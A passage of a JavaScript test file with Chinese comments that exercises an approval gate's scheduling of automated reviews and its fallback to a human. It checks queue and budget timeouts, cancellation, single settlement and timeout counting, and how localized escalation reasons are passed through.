      verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'late', toolCalls: 0, fields: {} },
    },
  );
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.timers.filter((entry) => entry.label === 'review').length, 0, '不武装审查计时器');
  assert.equal(state.settles[0].stage, 'assembly', '环节记装配');
  assert.match(state.injections[0], /超时环节：装配超时（[^）]*排队等待期间耗尽[^）]*） 400 ms/u, '装配归类开头＋排队等待期间耗尽说明（requirements §4.3／H6）');
});

/** 真调度器接线的审查替身（与 lib/index.js 的 rt.review 同形，design §5.3 计数口径）：排队发生在
 * 调度器内、onReviewStart 在出队交接复核后触发；调度失败映射 error verdict，queue-timeout 带真实
 * 环节与请求绑定的等待上限。 */
function wireSchedulerReview(rt, scheduler, options = {}) {
  rt.review = async (req, _located, _pre, _cfg, opts) => {
    // 调度入口回调（design §4.3）：与生产 index.js 同契约——进入调度器排队前同步触发，
    // gate 借此清除装配计时器（排队与审查段由两态预算计时器承担）。
    try {
      opts?.onQueueEnter?.();
    } catch { /* 调度入口回调故障不改变调度 */ }
    const result = await scheduler.run(
      { sessionId: 's1', callId: req?.callId },
      async (queueMs) => {
        options.onTask?.(queueMs);
        opts?.onReviewStart?.(queueMs);
        if (options.taskDelayMs !== undefined) await delay(options.taskDelayMs);
        return options.verdict ?? { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'ok', toolCalls: 0, fields: {} };
      },
      { signal: opts?.signal },
    );
    if (result.ok !== true) {
      const reason = `审查未执行：${result.reason}`;
      return {
        decision: 'error',
        reason,
        toolCalls: 0,
        fields: { degraded: result.reason, tools: 0, reason },
        ...(result.reason === 'queue-timeout'
          ? { timedOut: true, timeoutStage: 'queue', timeoutMs: result.timeoutMs, queueMs: result.queueMs }
          : {}),
      };
    }
    if (result.value.decision !== 'allow' && result.value.superseded !== true) scheduler.record(result.value.decision);
    return result.value;
  };
}

test('排队段预算计时器（design §4.3 开启态）：持续无许可——预算到点即结算，不等排队上限', async () => {
  const runOnce = async (queueCountsTowardReview) => {
    const cfg = baseConfig({
      reviewer: { timeoutMs: 300 },
      concurrency: { max: 0, queueTimeoutMs: 1000, queueCountsTowardReview },
    });
    const { rt, state, next } = makeRt(cfg);
    const scheduler = createScheduler({ readConcurrency: () => cfg.concurrency });
    wireSchedulerReview(rt, scheduler);
    const t0 = Date.now();
    const outcome = await onApprovalRequest(request(), next, rt);
    return { outcome, elapsed: Date.now() - t0, state, scheduler };
  };
  const on = await runOnce(true);
  assert.equal(on.outcome, 'rejected');
  assert.ok(on.elapsed < 700, `开启态按审查预算到点结算（实得 ${on.elapsed}ms，不等 1000ms 排队上限）`);
  assert.equal(on.state.settles.length, 1, '只结算一次');
  assert.equal(on.state.settles[0].stage, 'assembly', '环节记装配（预算线归属）');
  assert.equal(on.state.settles[0].source, 'timeout');
  assert.equal(on.state.settles[0].queueMs, undefined, 'queueMs 缺失＝从未取得许可，不伪造');
  assert.match(on.state.settles[0].reason ?? '', /排队等待中耗尽/u, '理由点明排队等待耗尽（§8.4 可辨识）');
  assert.match(on.state.injections[0], /装配超时（[^）]*排队等待期间耗尽/u, '通知以装配归类开头并说明排队等待期间耗尽（§4.3 因果）');
  assert.match(on.state.injections[0], /300 ms/u, '通知携审查时限数值');
  assert.ok(!/证据采集|配置读取|模型解析|回查/u.test(on.state.injections[0]), '通知不宣称装配步骤未完成');
  assert.equal(on.state.countTimeouts, 1, '计数恰一次（gate countTimeout，与装配超时同路）');
  assert.equal(on.scheduler.state().queued, 0, '排队项已移除（中止监听与排队取消同路径）');
  const off = await runOnce(false);
  assert.equal(off.outcome, 'rejected');
  assert.ok(off.elapsed >= 700, `关闭态维持独立排队计时（实得 ${off.elapsed}ms）`);
  assert.equal(off.state.settles[0].stage, 'queue', '关闭态按排队上限结算（环节 queue）');
  assert.equal(off.state.countTimeouts, 0, '排队超时不计冷却（design §5.3 既有口径）');
});

test('排队计时开关按请求进入时快照绑定（design §12.4）：在队期间热改不影响已进入请求', async () => {
  // 请求进入时开关开启（预算 40ms、max=0 持续无许可）；在队期间配置热改为关闭＋审查时限
  // 放宽到 3000ms——请求仍按进入时的开启值在预算到点处按装配环节结算并计数，热改后的
  // 审查时限与开关取值对本请求不生效（快照绑定，design §5.1 请求绑定项）。
  const cfgOn = baseConfig({ reviewer: { timeoutMs: 40 }, concurrency: { max: 0, queueTimeoutMs: 2000, queueCountsTowardReview: true } });
  const cfgOff = baseConfig({ reviewer: { timeoutMs: 3000 }, concurrency: { max: 0, queueTimeoutMs: 2000, queueCountsTowardReview: false } });
  let live = cfgOn;
  const { rt, state, next } = makeRt(cfgOn);
  rt.configFor = async () => live;
  const scheduler = createScheduler({ readConcurrency: () => live.concurrency });
  wireSchedulerReview(rt, scheduler);
  const t0 = Date.now();
  const settledPromise = onApprovalRequest(request(), next, rt);
  await delay(10);
  live = cfgOff; // 在队期间热改：开关转关、审查时限放宽。
  const outcome = await settledPromise;
  const elapsed = Date.now() - t0;
  assert.equal(outcome, 'rejected');
  assert.equal(state.settles.length, 1);
  assert.equal(state.settles[0].stage, 'assembly', '按进入时开启值：预算到点按装配环节结算');
  assert.equal(state.countTimeouts, 1, '按开启值计数一次');
  assert.ok(elapsed < 400, `进入时开启值在预算 40ms 处结算（实得 ${elapsed}ms，不受热改后 3000ms 审查时限与关闭开关影响）`);
});

test('排队段预算计时器：预算耗尽结算后迟到放宽不复活——不执行、不二次结算、不重复计数', async () => {
  const cfg = baseConfig({ reviewer: { timeoutMs: 400 }, concurrency: { queueTimeoutMs: 3000, queueCountsTowardReview: true } });
  const { rt, state, next } = makeRt(cfg);
  let rule = { ...cfg.concurrency, max: 0 };
  const scheduler = createScheduler({ readConcurrency: () => rule });
  let taskStarted = false;
  wireSchedulerReview(rt, scheduler, { onTask: () => { taskStarted = true; } });
  const settledPromise = onApprovalRequest(request(), next, rt);
  await delay(700); // 预算 400ms 已耗尽并结算
  rule = { ...rule, max: 1 };
  scheduler.reevaluate();
  // 放宽后再等 50ms（随预算放大自 30ms 同步放宽）：若迟到许可错误启动任务或产生二次结算/计数，此窗内必然暴露。
  await delay(50);
  assert.equal(taskStarted, false, '迟到的许可放宽不执行任务（排队项已被预算到点移除）');
  const outcome = await settledPromise;
  assert.equal(outcome, 'rejected');
  assert.equal(state.settles.length, 1, '不二次结算');
  assert.equal(state.countTimeouts, 1, '不重复计数');
  assert.equal(scheduler.state().queued, 0);
  assert.equal(scheduler.state().inFlight, 0, '迟到放宽不产生在飞');
});

test('排队段预算计时器：及时获得许可——交接清除排队段计时器、武装真实审查计时器，结算正常', async () => {
  // 时限留足收尾界脱敏与允许结算点复查的负载裕度（步骤 5 按截止折算转拒迟到 allow）。
  const cfg = baseConfig({ reviewer: { timeoutMs: 1500 }, concurrency: { max: 1, queueCountsTowardReview: true } });
  const { rt, state, next } = makeRt(cfg);
  const scheduler = createScheduler({ readConcurrency: () => cfg.concurrency });
  let inTask;
  const taskStarted = new Promise((resolve) => { inTask = resolve; });
  wireSchedulerReview(rt, scheduler, { onTask: () => { inTask(); }, taskDelayMs: 60 });
  const settledPromise = onApprovalRequest(request(), next, rt);
  await taskStarted;
  // 许可交接复核之后：装配竞速计时器已随调度入口回调（onQueueEnter）清除——其职责终结于
  // 调度入口（design §4.3「等待点一律入已武装竞速」）；排队段预算计时器（label=assembly）
  // 由交接同步块清除——此刻两个 assembly 计时器都已 cleared。
  const assemblyTimers = state.timers.filter((entry) => entry.label === 'assembly');
  assert.equal(assemblyTimers.length, 2, '装配竞速计时器＋排队段预算计时器');
  assert.equal(assemblyTimers.filter((entry) => entry.cleared === true).length, 2, '调度入口清装配竞速计时器、许可交接清排队段预算计时器');
  const outcome = await settledPromise;
  assert.equal(outcome, 'allowed-once');
  assert.ok(state.timers.some((entry) => entry.label === 'review'), '出队后武装真实审查计时器');
  assert.equal(state.countTimeouts, 0, '正常路径不计数');
  assert.equal(state.settles.length, 1);
});

test('排队段预算计时器：排队中人工先答——迟到的预算到点不改判、不计数、不追加结算', async () => {
  const cfg = baseConfig({
    fallback: 'ask',
    reviewer: { timeoutMs: 400 },
    human: { timeoutMs: 10000 },
    concurrency: { max: 0, queueTimeoutMs: 3000, queueCountsTowardReview: true },
  });
  const { rt, state, next } = makeRt(cfg);
  const scheduler = createScheduler({ readConcurrency: () => cfg.concurrency });
  wireSchedulerReview(rt, scheduler);
  const settledPromise = onApprovalRequest(request(), next, rt);
  await delay(100);
  await tick();
  assert.ok(state.humanWaiters.length >= 1, '开卡模式已登记人工等待');
  state.humanWaiters[0].resolve('allowed-once');
  const outcome = await settledPromise;
  assert.equal(outcome, 'allowed-once');
  assert.equal(state.settles[0].source, 'human', '人工先答结算');
  await delay(500); // 预算 400ms 的到点若穿透 settled 复核，此刻已暴露
  assert.equal(state.settles.length, 1, '迟到的预算到点不改判（收尾清理已拆除计时器）');
  assert.equal(state.countTimeouts, 0, '人工先答后不计数');
});

test('排队段预算计时器：排队中请求取消——cancelled 结算，迟到到点不复活', async () => {
  const cfg = baseConfig({ reviewer: { timeoutMs: 400 }, concurrency: { max: 0, queueTimeoutMs: 3000, queueCountsTowardReview: true } });
  const { rt, state, next } = makeRt(cfg);
  const scheduler = createScheduler({ readConcurrency: () => cfg.concurrency });
  wireSchedulerReview(rt, scheduler);
  const controller = new AbortController();
  const settledPromise = onApprovalRequest(request(controller.signal), next, rt);
  await delay(100);
  controller.abort();
  const outcome = await settledPromise;
  assert.equal(outcome, 'cancelled');
  assert.equal(state.settles[0].source, 'signal');
  await delay(500);
  assert.equal(state.settles.length, 1, '迟到到点不改判');
  assert.equal(state.countTimeouts, 0, '取消路径不计数');
  assert.equal(scheduler.state().queued, 0, '排队项随取消移除');
});

test('排队段预算计时器回调抛错：label=assembly 经 settleCallbackError 按装配环节结算并补计数', async () => {
  const cfg = baseConfig({ reviewer: { timeoutMs: 60 }, concurrency: { max: 0, queueTimeoutMs: 2000, queueCountsTowardReview: true } });
  const { rt, state, next } = makeRt(cfg, { timerFireThrows: 'assembly' });
  const scheduler = createScheduler({ readConcurrency: () => cfg.concurrency });
  wireSchedulerReview(rt, scheduler);
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide.source, 'error');
  assert.match(decide.reason ?? '', /计时回调抛错（assembly）/u, 'decide 点名 assembly 环节');
  assert.equal(state.settles[0].stage, 'assembly', '环节记装配（label 映射）');
  assert.equal(state.countTimeouts, 1, '回调抛错补一次计数（任务未开始、无任务体计数可走）');
});

test('排队段预算计时器：排队失败转人工后不再武装——人工等待跨过审查预算截止不计数（design §5.3 未执行任务不计）', async () => {
  // queueMax=0 满员即拒（queue-overflow，未执行任务）→ error 判定 → fallback=ask 转人工第二竞速；
  // 审查竞速已由结论胜出但审批未结算——排队段预算计时器若不清，人工等待（600ms）跨过预算
  // 截止（400ms）会误 countTimeout 并进冷却判定（此前实证连续三次即打开冷却）。
  const cfg = baseConfig({
    fallback: 'ask',
    reviewer: { timeoutMs: 400 },
    human: { timeoutMs: 600 },
    concurrency: { max: 0, queueMax: 0, queueCountsTowardReview: true },
  });
  const { rt, state, next } = makeRt(cfg);
  const scheduler = createScheduler({ readConcurrency: () => cfg.concurrency });
  wireSchedulerReview(rt, scheduler);
  const t0 = Date.now();
  const outcome = await onApprovalRequest(request(), next, rt);
  const elapsed = Date.now() - t0;
  assert.equal(outcome, 'rejected');
  assert.equal(state.settles.length, 1, '只结算一次（人工超时）');
  assert.equal(state.settles[0].stage, 'human', '按人工超时结算（排队失败转人工的既定路径）');
  assert.equal(state.countTimeouts, 0, '排队失败未执行任务：人工等待跨过审查预算截止不计数（不进冷却判定）');
  assert.ok(elapsed >= 300, `确实等了人工时限（实得 ${elapsed}ms ≥ 600ms 预算的一半）`);
  const handoff = state.audits.find((entry) => entry.phase === 'handoff');
  assert.ok(handoff, '确实转了人工（handoff 行在场）');
  assert.match(handoff.decision ?? '', /ask/u);
  // 队列已满（queue-overflow）转人工：审查从未开始（onReviewStart 未触达）——材料固定
  // 投影为 false，未固定审查材料（未进入审查不得冒称已固定——服务端侧）。
  const waitingEntry = state.pending.find((entry) => entry.op === 'set' && entry.state === 'waiting-human');
  assert.ok(waitingEntry, '排队失败转人工登记了 waiting-human');
  assert.equal(waitingEntry.materialFixed, false, '队列已满转人工：材料未固定');
});

test('排队超时转人工：卡片原因保留排队环节（queue-timeout），不冒充审查超时', async () => {
  // max=0 且 queueMax>0、queueTimeoutMs 短：请求入队后按排队等待上限失败（结算 timeoutStage=queue，
  // 审查未执行），fallback=ask 转人工——waiting-human 的 cause 必须是 queue-timeout 而非 timeout，
  // 理由留空（超时类别不带理由位）；卡片据此按排队环节表述，不误导为审查超时。
  const cfg = baseConfig({
    fallback: 'ask',
    reviewer: { timeoutMs: 5000 },
    human: { timeoutMs: 800, timeoutFrom: 'handoff' },
    concurrency: { max: 0, queueMax: 4, queueTimeoutMs: 40, queueCountsTowardReview: false },
  });
  const { rt, state, next } = makeRt(cfg);
  const scheduler = createScheduler({ readConcurrency: () => cfg.concurrency });
  wireSchedulerReview(rt, scheduler);
  const promise = onApprovalRequest(request(), next, rt);
  // 排队超时（40ms）与升权理由脱敏（隔离工作者往返）都在首写之前：轮询等登记在场。
  for (let i = 0; i < 600 && !state.pending.some((entry) => entry.op === 'set' && entry.state === 'waiting-human'); i += 1) await delay(5);
  const waiting = state.pending.find((entry) => entry.op === 'set' && entry.state === 'waiting-human');
  assert.ok(waiting, '排队超时转人工后登记 waiting-human');
  assert.equal(waiting.cause, 'queue-timeout', '排队超时保留真实超时环节');
  assert.equal(waiting.reason, '', '超时类别不带理由位');
  assert.equal(waiting.materialFixed, false, '排队超时转人工：审查未执行、材料未固定');
  state.humanWaiters[0].resolve('rejected');
  assert.equal(await promise, 'rejected');
});

test('排队段预算计时器（design §7.4 开启态卡片）：登记即携带预算截止，状态迁移带 deadlineKind=review', async () => {
  const cfg = baseConfig({ reviewer: { timeoutMs: 500 }, concurrency: { max: 0, queueTimeoutMs: 3000, queueCountsTowardReview: true } });
  const { rt, state, next } = makeRt(cfg);
  const scheduler = createScheduler({ readConcurrency: () => cfg.concurrency });
  wireSchedulerReview(rt, scheduler);
  const controller = new AbortController();
  const settledPromise = onApprovalRequest(request(controller.signal), next, rt);
  // 首写要等升权理由脱敏（隔离工作者往返，design §12.5）：轮询等登记在场。
  for (let i = 0; i < 600 && state.pending.find((entry) => entry.op === 'set') === undefined; i += 1) await delay(5);
  const firstSet = state.pending.find((entry) => entry.op === 'set');
  assert.ok(firstSet, '卡片状态已登记');
  assert.equal(firstSet.state, 'reviewing');
  assert.ok(Number.isFinite(firstSet.deadlineAt), '开启态登记即携带截止（不待出队回调补写）');
  assert.equal(firstSet.deadlineKind, 'review', '截止类别标审查预算线');
  // 服务端侧红点：带预算截止的排队段条目材料仍未固定——预算计时与材料固定
  // 是两个独立事实，不得由截止时刻推断。
  assert.equal(firstSet.materialFixed, false, '开启态排队段：带预算截止但材料未固定');
  controller.abort();
  await settledPromise.then(() => {}, () => {});
});

test('排队段预算计时器：许可恰在预算耗尽边界到达——assembly 环节结算、恰一次计数、执行位不滞留（两路径同形）', async () => {
  // 设计只定「先到先结算、互不改判」：预算到点先赢＝gate countTimeout；许可交接先赢＝出队复核
  // assembly-exhausted、计数经任务体（该形态另由「等待连同装配耗尽预算」用例钉住）。本用例断言
  // 边界竞速的不变量：同形状（rejected/timeout/assembly）、恰一次计数、无二次结算与在飞滞留。
  const cfg = baseConfig({ reviewer: { timeoutMs: 400 }, concurrency: { queueTimeoutMs: 3000, queueCountsTowardReview: true } });
  const { rt, state, next } = makeRt(cfg);
  let rule = { ...cfg.concurrency, max: 0 };
  const scheduler = createScheduler({ readConcurrency: () => rule });
  let taskCounted = 0;
  rt.review = async (req, _located, _pre, _c, opts) => {
    const result = await scheduler.run(
      { sessionId: 's1', callId: req?.callId },
      async (queueMs) => {
        opts?.onReviewStart?.(queueMs);
        // 交接后信号已中止（预算耗尽）：按超时标记返回 error 判定（与生产 reviewer 同口径）。
        if (opts?.signal?.aborted === true) {
          scheduler.record('error');
          taskCounted += 1;
          return { decision: 'error', reason: 'review timeout', toolCalls: 0, fields: {} };
        }
        return { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'ok', toolCalls: 0, fields: {} };
      },
      { signal: opts?.signal },
    );
    if (result.ok !== true) {
      const reason = `审查未执行：${result.reason}`;
      return {
        decision: 'error', reason, toolCalls: 0, fields: { degraded: result.reason, tools: 0, reason },
        ...(result.reason === 'queue-timeout' ? { timedOut: true, timeoutStage: 'queue', timeoutMs: result.timeoutMs, queueMs: result.queueMs } : {}),
      };
    }
    return result.value;
  };
  const settledPromise = onApprovalRequest(request(), next, rt);
  await delay(401); // 与预算 400ms 的边界
  rule = { ...rule, max: 1 };
  scheduler.reevaluate();
  const outcome = await settledPromise;
  assert.equal(outcome, 'rejected');
  assert.equal(state.settles.length, 1, '只结算一次');
  assert.equal(state.settles[0].stage, 'assembly');
  assert.equal(state.settles[0].source, 'timeout');
  assert.equal(state.countTimeouts + taskCounted, 1, `恰一次计数（gate ${state.countTimeouts} 次＋任务体 ${taskCounted} 次）`);
  assert.equal(scheduler.state().inFlight, 0, '执行位不滞留');
  assert.equal(scheduler.state().queued, 0);
});

test('结算跨度起点恒为请求进入（design §8.5 装配差值口径）：装配等待计入审批跨度', async () => {
  const { rt, state, next } = makeRt(baseConfig({ reviewer: { timeoutMs: 5000 } }), {
    configForDelayMs: 40,
    verdict: { decision: 'allow', authorizationBasis: { status: 'ok' }, reason: 'ok', toolCalls: 0, fields: {} },
  });
  const entryAt = Date.now();
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once');
  const settle = state.settles[0];
  assert.ok(settle.startedAt >= entryAt - 2 && settle.startedAt <= entryAt + 5, '结算起点＝请求进入锚点（不是 screen 之后的时刻）');
  assert.ok(settle.endedAt - settle.startedAt >= 35, '起止差捕捉到装配等待（40ms 配置读取计入审批一侧）');
});

test('人工时限为 0 时不登记人工阶段卡片状态，交人工立即按拒绝结算（requirements §4.2）', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', reviewer: { timeoutMs: 30000 }, human: { timeoutMs: 0, timeoutFrom: 'handoff' } }),
    { verdict: { decision: 'deny', reason: 'x', toolCalls: 0, fields: {} } },
  );
  const promise = onApprovalRequest(request(), next, rt);
  // 首写要等升权理由脱敏（隔离工作者往返，design §12.5）：轮询等两写齐备（初写＋出队补写）。
  for (let i = 0; i < 600 && state.pending.filter((entry) => entry.op === 'set').length < 2; i += 1) await delay(5);
  // handoff 起算的零人工时限不预先耗尽竞速：出队回调先于结算武装（守卫不触发），reviewing
  // 两写＝排队段初写（无截止）＋出队补写（带审查截止）；deny 交人工遇人工 0 立即按拒绝结算，
  // 不登记无截止时间的人工待决状态（§4.3）。（request 起算的零时限变体＝G6：结算先于回调，
  // 守卫挡下补写、恰一写。）
  const sets = state.pending.filter((entry) => entry.op === 'set');
  assert.equal(sets.length, 2, 'reviewing 初写＋出队回调补写两条，没有人工阶段状态');
  assert.equal(sets[0].state, 'reviewing');
  assert.equal(sets[0].deadlineAt, undefined, '排队段不带审查截止');
  assert.equal(sets[1].state, 'reviewing');
  assert.ok(Number.isFinite(sets[1].deadlineAt), '出队回调补写后审查截止在场');
  assert.equal(sets[1].deadlineKind, 'review');
  // 条目在入口登记（humanCardDuringReview 默认开）后立即被超时结算清理：没有人工等待段。
  assert.equal(state.humanRegistrations.length, 1);
  const outcome = await promise;
  assert.equal(outcome, 'rejected');
});

test('handoff 起算＋人工零时限＋关弹卡时不弹马上消失的卡片（requirements §4.2）', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({
      fallback: 'ask',
      reviewer: { timeoutMs: 30000 },
      human: { timeoutMs: 0, timeoutFrom: 'handoff' },
      ui: { humanCardDuringReview: false },
    }),
    { verdict: { decision: 'deny', reason: 'x', toolCalls: 0, fields: {} } },
  );
  const promise = onApprovalRequest(request(), next, rt);
  await tick();
  await tick();
  // 关闭「审查期间弹卡」＋handoff 起算＋人工时限 0：交人工即耗尽，待决条目一次都不该登记
  // （登记马上清理＝requirements §4.2 禁止的马上消失卡片），直接按人工超时结算。
  assert.equal(state.humanRegistrations.length, 0, '零时限人工不弹卡：待决条目一次都不登记');
  const outcome = await promise;
  assert.equal(outcome, 'rejected');
  const decide = state.audits.find((entry) => entry.phase === 'decide');
  assert.equal(decide.source, 'timeout', '按人工超时结算');
  assert.equal(state.audits.some((entry) => entry.phase === 'handoff'), false, '没有真的交人工：不写 handoff 行');
  const settle = state.settles.at(-1);
  assert.equal(settle.outcome, 'rejected');
  assert.equal(settle.source, 'timeout');
  assert.equal(settle.stage, 'human', '环节是人工（虽然未真的等待）');
  assert.equal(settle.humanWaitMs, undefined, '未交人工：humanWaitMs 缺失');
});

// ── 人工 request 起算的预算覆盖装配前置等待 ────────────────────
// 组义（G1–G10 为套内自编组号）：验证 human.timeoutFrom='request' 时人工预算的起算点、
// 装配等待对预算的消耗、耗尽语义（不弹卡/不 next）与交人工后的计时器重建、取消与迟到结算。

test('G1 request 起算：configFor 延迟 100ms 耗尽 20ms 人工预算 → 不调 next，按人工超时拒绝（关卡）', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 20, timeoutFrom: 'request' }, reviewer: { timeoutMs: 2000 }, ui: { humanCardDuringReview: false } }),
    { configForDelayMs: 100, verdict: { decision: 'deny', reason: 'late', toolCalls: 0, fields: {} } },
  );
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(state.nextCalls, 0, '预算耗尽：不调人工 next（关卡不弹卡）');
  // 结算恰一条：source=timeout、stage=human、humanWaitMs 缺失（未真的交人工）。
  const settle = state.settles.at(-1);
  assert.equal(settle.outcome, 'rejected');
  assert.equal(settle.source, 'timeout');
  assert.equal(settle.stage, 'human');
  assert.equal(settle.humanWaitMs, undefined, '未交人工：humanWaitMs 缺失');
  assert.equal(state.audits.some((entry) => entry.phase === 'handoff'), false, '无 handoff 行');
  assert.match(state.injections[0], /超时环节：人工未在时限内响应 20 ms/u, '注入超时文案环节为人工');
  // 未建任何人工计时器：预算耗尽不重新赠予全额。
  assert.equal(state.timers.some((entry) => entry.label === 'human'), false, '预算耗尽不建人工计时器');
});

test('G2 request 起算：装配等待已耗尽预算时，开卡模式登记条目后立即超时清理（与人工 0 同权）', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 20, timeoutFrom: 'request' }, reviewer: { timeoutMs: 2000 } }),
    { configForDelayMs: 100, verdict: { decision: 'deny', reason: 'late', toolCalls: 0, fields: {} } },
  );
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  // 开卡模式：待决条目随审查开始登记（登记=1），随后被立即结算由收尾清理释放。
  assert.equal(state.humanRegistrations.length, 1, '待决条目随审查开始登记恰一次');
  const sets = state.pending.filter((entry) => entry.op === 'set');
  assert.equal(sets.length, 1, '只有 reviewing 状态，无 waiting-human');
  assert.equal(sets[0].state, 'reviewing');
  const clears = state.pending.filter((entry) => entry.op === 'clear');
  assert.equal(clears.length, 1, '状态条目清理恰一次');
  assert.equal(state.humanReleases.length, 1, '收尾释放人工通道登记（撤回＝条目清理）');
  const settle = state.settles.at(-1);
  assert.equal(settle.source, 'timeout');
  assert.equal(settle.stage, 'human');
  // 直接断言未建任何人工计时器：错误实现建全额计时器后到点结算时其余断言照过，本断言拦截。
  assert.equal(state.timers.some((entry) => entry.label === 'human'), false, '耗尽预算不建人工计时器（不重新赠予）');
});

test('G3 request 起算：预算尚有余额 → 交人工计时器只用剩余', async (t) => {
  let now = Date.now();
  t.mock.method(Date, 'now', () => now);
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 100, timeoutFrom: 'request' }, reviewer: { timeoutMs: 2000 } }),
    { verdict: { decision: 'deny', reason: 'risky', toolCalls: 0, fields: {} } },
  );
  const configFor = rt.configFor;
  rt.configFor = async (...args) => {
    now += 30;
    return configFor(...args);
  };
  // 等待真实交接事件，不用固定等待时间猜测审查是否完成。
  let notifyHandoff;
  const handoff = new Promise((resolve) => { notifyHandoff = resolve; });
  const audit = rt.audit;
  rt.audit = (fields) => {
    audit(fields);
    if (fields.phase === 'handoff') notifyHandoff();
  };
  const promise = onApprovalRequest(request(), next, rt);
  await handoff;
  assert.ok(state.audits.some((entry) => entry.phase === 'handoff'), '预算有余额：真的交人工');
  const humanTimers = state.timers.filter((entry) => entry.label === 'human');
  assert.equal(humanTimers.length, 2, '审查期间与交人工时各建立一个计时器');
  for (const timer of humanTimers) {
    assert.equal(timer.ms, 100 - 30, '人工计时器精确扣除装配已耗预算');
  }
  state.humanWaiters[0].resolve('rejected');
  const outcome = await promise;
  assert.equal(outcome, 'rejected');
  const settle = state.settles.at(-1);
  assert.equal(settle.source, 'human', '人工作答后按 human 结算');
});

test('G4 request 起算：waiting-human 的可见截止时间从请求进入起算', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 600, timeoutFrom: 'request' }, reviewer: { timeoutMs: 2000 } }),
    { configForDelayMs: 150, verdict: { decision: 'deny', reason: 'risky', toolCalls: 0, fields: {} } },
  );
  const entry = Date.now();
  const promise = onApprovalRequest(request(), next, rt);
  // 等装配延迟（150ms）、审查完成与升权理由脱敏（隔离工作者往返，design §12.5）后再观测：
  // 轮询等 waiting-human 登记在场。
  for (let i = 0; i < 600 && !state.pending.some((entry_) => entry_.op === 'set' && entry_.state === 'waiting-human'); i += 1) await delay(5);
  const waiting = state.pending.filter((entry_) => entry_.op === 'set').find((entry_) => entry_.state === 'waiting-human');
  assert.ok(waiting, '应进入 waiting-human');
  // 筛查时刻＝reviewing 状态登记的 startedAt（screen 之后、configFor 延迟已消耗）。
  const reviewing = state.pending.filter((entry_) => entry_.op === 'set').find((entry_) => entry_.state === 'reviewing');
  assert.ok(reviewing, '应有 reviewing 状态');
  // 截止时间＝请求进入＋全额：从 entry 起算不超全额＋容差（定时器精度），且严格早于「筛查时刻＋全额」
  // （configFor 延迟 150ms 保证两时刻可区分），证明起点在装配之前。
  assert.ok(waiting.deadlineAt - entry <= 600 + 60, `deadlineAt 应从请求进入起算（entry+600±容差，差 ${waiting.deadlineAt - entry}）`);
  assert.ok(waiting.deadlineAt < reviewing.startedAt + 600, `deadlineAt 严格早于筛查时刻+全额（${waiting.deadlineAt} < ${reviewing.startedAt + 600}）`);
  state.humanWaiters[0].resolve('rejected');
  await promise;
});

test('G5 handoff 起算：装配等待不改变交人工后的全额计时器', async () => {
  const { rt, state, next } = makeRt(
    baseConfig({ fallback: 'ask', human: { timeoutMs: 600, timeoutFrom: 'handoff' }, reviewer: { timeoutMs: 2000 } }),
    { configForDelayMs: 150, verdict: { decision: 'deny', reason: 'risky', toolCalls: 0, fields: {} } },
  );
  const promise = onApprovalRequest(request(), next, rt);
  // 等装配延迟（150ms）、审查完成与升权理由脱敏（隔离工作者往返，design §12.5）后再观测：
  // 轮询等人工计时器在场。
  for (let i = 0; i < 600 && state.timers.find((entry) => entry.label === 'human') === undefined; i += 1) await delay(5);
  const humanTimer = state.timers.find((entry) => entry.label === 'human');
  assert.ok(humanTimer, 'handoff 起算建立人工计时器');
  assert.equal(humanTimer.ms, 600, 'handoff 起算给全额（装配等待不吃预算）');
  state.humanWaiters[0].resolve('rejected');
  await promise;
});

/**
 * 跑一次 gate 调用并取卡片首写条目（design §12.5 H7 用例共用）：升权理由送客户端前要过
 * 收尾界脱敏（隔离工作者往返），首写时点因此是异步的——轮询等首次登记在场，不猜固定延迟。
 * @param {object} requestOverrides - 请求覆盖（displayReason/reason 等）。
 * @param {object | undefined} cfgOverrides - baseConfig 覆盖（language 等）。
 * @returns {Promise<object>} 首次 set 的 pending 记录。
 */
async function escalationEntryOf(requestOverrides, cfgOverrides) {
  const { rt, state, next } = makeRt(
    baseConfig({
      fallback: 'ask',
      human: { timeoutMs: 5000, timeoutFrom: 'handoff' },
      ...(cfgOverrides === undefined ? {} : cfgOverrides),
    }),
    { verdict: { decision: 'deny', reason: 'risky', toolCalls: 0, fields: {} } },
  );
  const promise = onApprovalRequest({ ...request(), ...requestOverrides }, next, rt);
  let registered;
  for (let i = 0; i < 600 && registered === undefined; i += 1) {
    await delay(5);
    registered = state.pending.find((entry) => entry.op === 'set');
  }
  state.humanWaiters[0].resolve('rejected');
  await promise;
  return registered;
}

test('H7 升权理由 union（design §12.5）：displayReason 保留完整语言分支透传，服务端不按 language.ui 拍平；非法形态按缺席取 reason', async () => {
  // 宿主升权主场景：displayReason 是 LocalizedText 对象（dsh-sandbox 每次升权都带 {en, zh}）。
  // 服务端不得按 auto 猜 en、不把对象提前压成字符串：ui 任意档都透传完整分支，语言选择
  // 发生在各客户端页面（同一审批在两个不同 UI 语言页面显示各自分支）。
  const display = { en: 'Allow this operation with danger-full-access permissions: x', zh: '允许本次操作使用 danger-full-access 权限：x' };
  for (const language of [{ agent: 'zh', ui: 'zh' }, { agent: 'en', ui: 'en' }, { agent: 'zh' }]) {
    const entry = await escalationEntryOf({ displayReason: display }, { language });
    assert.deepEqual(
      entry.escalationReason,
      { en: display.en, zh: display.zh },
      `ui=${language.ui ?? 'auto'} 档：对象完整分支透传（不解析、不压平）`,
    );
  }
  // zh 键缺席：en（协议必填回退键）仍在——对象成立；zh 档页面按宿主 resolveText 规则回退 en。
